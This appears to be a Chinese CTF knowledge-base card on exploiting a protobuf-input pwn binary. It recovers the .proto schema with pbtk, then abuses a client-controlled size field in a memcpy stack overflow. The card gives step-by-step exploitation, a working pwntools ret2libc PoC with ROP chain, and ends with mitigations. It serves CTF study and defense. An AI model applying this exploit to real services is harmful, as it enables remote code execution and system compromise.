---
id: ctf-pwn-protobuf-stdin-schema-recover-size-memcpy-stack-overflow
title: protobuf 序列化输入的 PWN：先从二进制描述符还原 .proto 重建客户端，再打消息 size 字段驱动的 memcpy 栈溢出 ret2libc
type: scenario
domain: ctf
path: ctf/pwn
technique: protobuf-stdin-message-schema-recover-size-memcpy-stack-overflow
tags:
- pwn
- protobuf
- schema-recovery
- pbtk
- stack-overflow
- ret2libc
- linux
- ctf
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-13'
updated: '2026-12-13'
verification:
  verified_by: V1161
  verified_at: '2026-12-13T13:50:50+08:00'
  notes: 已对照原文与图01-14核对：pbtk 还原 message.proto 的 name=1/phoneNumber=2/buffer=3/size=4 与 .rodata 描述符一致，Gift 泄露 puts 地址、Length 568 payload 发送后拿到 shell（ls 可见 exp 产物）；原文手读 protobuf-c 描述符部分自述存疑，卡片未照抄，按 pbtk 输出写；confidence 保持 medium，未复测。
url: /docs/ctf/pwn/ctf-pwn-protobuf-stdin-schema-recover-size-memcpy-stack-overflow/
draft: false
kb_aliases:
- protobuf pwn 交互
- .proto 还原
- pbtk 提取 proto
- ParseFromArray 解析
- 消息 size 字段栈溢出
---

## 一句话结论

当 pwn 目标从 stdin 读取 protobuf 序列化消息、用 `google::protobuf::MessageLite::ParseFromArray` 解析成功后才进入业务分支时，直接发普通字节只会得到 Parse Error——必须先还原消息 schema（首选 pbtk 扫描二进制内嵌描述符自动生成 `.proto`，辅以 IDA 中 `message.proto`/`protoMessage`/字段名等字符串手读），再用 `protoc --python_out` 生成 Python 绑定合法构造消息；本例消息的 `buffer(bytes)` 与 `size(uint32)` 两个字段被业务代码直接 `memcpy` 进固定栈缓冲区且拷贝长度取客户端可控的 `size`，填入 ROP 链即可栈溢出 ret2libc 拿 shell。

## 原理

- **为什么普通输入不行**：protobuf 是带字段 tag 的紧凑二进制格式，解析器按 schema 逐 tag 消费字节；`ParseFromArray(data, size)` 返回 false 时程序打印 `Protobuf Parse Error!` 并退出。不构造合法消息就进不了后续业务函数，因此这类题的第一道门槛是协议逆向而非内存漏洞。
- **为什么 schema 能从二进制里捞出来**：C++ libprotobuf 生成的代码会把 `FileDescriptorProto`（消息名、字段名、字段编号、label、类型）以序列化字节嵌在 `.rodata`，同时伴随 `message.proto`、`protoMessage`、`protoMessage.name`、`protoMessage.phoneNumber` 等描述符字符串。pbtk（Protobuf Toolkit）的 Step 1 会扫描这些描述符并反编译回 `.proto`；手工兜底时在 IDA 的 shift+F12 字符串窗口搜索上述字符串，按描述符表读取字段编号与类型即可重建。
- **本例还原出的 schema**（pbtk 输出与 `.rodata` 描述符一致）：`syntax = "proto2"`，消息 `protoMessage`：`optional string name = 1`、`optional string phoneNumber = 2`、`required bytes buffer = 3`、`required uint32 size = 4`。`required` 字段必须提供，否则序列化端同样报错。
- **为什么溢出成立**：程序先 `read(0, s, 0x1000)` 再解析；业务函数把消息里的 `buffer` 按消息里的 `size` 拷贝到栈上固定缓冲区，拷贝长度完全信任消息内的 `size` 字段（上限即 read 的 0x1000），而目标缓冲区远小于此。攻击者把 ROP 链放进 `buffer`、把 `size` 设为链长，解析成功后业务分支的 memcpy 即覆盖返回地址——这是“长度字段与数据字段由客户端同时控制”的典型序列化协议类栈溢出。
- **为什么要 ret2libc**：程序启动时先打印 `Gift: 0x...`（实测为 libc 中 `puts` 地址），泄露 libc 基址后 `system("/bin/sh")` 即可，无需依赖二进制自身 gadget 泄露。

## 触发条件

- 目标为 protobuf 序列化输入的 pwn 程序（本地 ELF 或远程服务），`ParseFromArray` 解析成功后才有漏洞分支；
- 二进制保留了 protobuf 生成代码的描述符（未被裁剪），或能通过其它方式恢复 `.proto`（reflection、出题附件、字符串/结构猜测）；
- 消息中存在“数据字段 + 长度字段”并直接用于 memcpy/read 等内存写入，目标缓冲区小于可传长度；
- 存在地址泄露（本例 Gift 打印 libc 地址）或其它绕过 PIE/ASLR 的手段；
- 运行环境需匹配二进制依赖的 libprotobuf 版本（本例 `libprotobuf.so.10` 附件自带，需补齐链接）。

## 利用步骤

1. 判型：`strings`/反编译中见到 `google::protobuf`、`MessageLite::ParseFromArray`、`libprotobuf.so` 即确认 protobuf 输入；`ldd ./pwn` 检查依赖，如 `libprotobuf.so.10 => not found`，把附件提供的 so 用 `ln -s` 放进 `/usr/lib` 或设置 `LD_LIBRARY_PATH` 后确认能跑。
2. 还原协议（自动）：安装 pbtk 依赖（`python3-pyqt5` 等，GUI 需 X11/WSLg），`git clone https://github.com/marin-m/pbtk && ./gui.py`，Step 1 "Extract .proto structures from apps" 选择目标二进制；产物落在 `~/.pbtk/protos/<binary名>/message.proto`，核对消息名与各字段编号/label/类型。
3. 生成客户端：`protoc --python_out=. message.proto` 得到 `message_pb2.py`（若手工写了 `.proto` 同样如此；C 语言场景则用 `protoc-c` 生成 `*.pb-c.c/h`）。
4. 交互验证：在 `exp.py` 里 `from pwn import *; import message_pb2`，先只填 required 字段发一条小消息，确认返回 `Parse Successfully`（本例业务会回显 Name/PhoneNumber/Length），证明 schema 正确。
5. 测偏移：反编译业务函数，确认 memcpy 目标缓冲区到返回地址的偏移（本例 exp 用 0x218 填充）与可控长度上限（本例 read 0x1000）。
6. 构造消息：`msg = message_pb2.protoMessage(); msg.name = b'gets'; msg.phoneNumber = b'260'; msg.buffer = b'A'*0x218 + p64(pop_rdi) + p64(binsh) + p64(ret) + p64(system); msg.size = len(msg.buffer)`；可选字段填任意合法值，required 字段必须设。
7. 发送 `msg.SerializeToString()`（不要额外加长度前缀/换行，`ParseFromArray` 用的就是完整读取长度），解析成功后触发 memcpy，ROP 执行 `system("/bin/sh")`。

## PoC

```python
from pwn import *
import message_pb2

io = process('./pwn')
libc = ELF('./libc.so.6')            # 或系统 libc，需与 Gift 泄露的 puts 匹配
io.recvuntil(b'Gift: ')
puts_addr = int(io.recv(14)[-12:], 16)
libc_base = puts_addr - libc.sym['puts']
system = libc_base + libc.sym['system']
pop_rdi = libc_base + 0x2a255        # 题环境 libc 特定偏移
binsh = libc_base + 0x19ce43
ret = libc_base + 0x2868c

payload = b'a' * 0x218 + p64(pop_rdi) + p64(binsh) + p64(ret) + p64(system)

msg = message_pb2.protoMessage()
msg.name = b'gets'                   # optional string = 1
msg.phoneNumber = b'260'             # optional string = 2
msg.buffer = payload                 # required bytes = 3
msg.size = len(payload)              # required uint32 = 4，业务 memcpy 直接使用
io.send(msg.SerializeToString())
io.interactive()
```

（偏移、libc 版本、gadget 偏移均为本题环境值，需按目标重新测量；原文用该 exp 打通并拿到 shell。）

## 变体与关联

- **手动兜底**：pbtk 无法解析（描述符被裁剪、静态链接、protobuf-lite）时，在 IDA 中搜 `.rodata` 的 `protoMessage`、`message.proto`、字段名与描述符表逐项还原。注意不同 protobuf 版本生成的描述符表布局不同，原文手读时对部分类型字节的解读自述存疑；以 pbtk 输出或运行时 `Parse Successfully` 回显为准，不要照抄猜测的字段编号（本例正确编号为 name=1/phoneNumber=2/buffer=3/size=4）。
- **变体**：proto3 无 `required` 且描述符无 default_value，字段编号从描述符读取而非猜测；protobuf-c 场景对应 `*__field_descriptors` 数组与 `protoc-c` 生成的 `pb-c.c/h`。
- **变体（有长度前缀/包裹层）**：若程序先读自定义头再 ParseFromArray，需按反编译确认长度字段位置，发送时自行拼接。
- **关联**：[[binary-pwn-stack-grpc-go-protobuf-extract-base64-fixed-buffer-orw]]（同为“先恢复 .proto 再打溢出”，但那条是 Go gRPC 传输 + base64 解码长度缺陷 + ORW；本条是 C++ libprotobuf 标准输入 + 消息 size 字段驱动的 memcpy + ret2libc，触发条件与 PoC 均不同）。
- **边界**：若服务端对 size 与缓冲区容量做校验，或 protobuf 解析层本身把 bytes 长度限制在缓冲区内，则该溢出点不成立。

## 检测与防御

- 代码层：任何从反序列化消息取出的长度/偏移都必须与目标缓冲区容量比较后再拷贝；不要用客户端提供的 `size` 决定 memcpy 长度，优先用实际解码长度。
- 协议层：对消息总长、单字段长度设上限并在解析前校验；在解析成功后进入业务逻辑前做二次边界检查。
- 运行/检测：protobuf 服务进程出现 SIGSEGV、返回地址被可控字节覆盖、短时间内巨量 `buffer` 字段等行为可作告警特征；构建时开启 canary/PIE/RELRO 提高此类溢出的利用门槛。
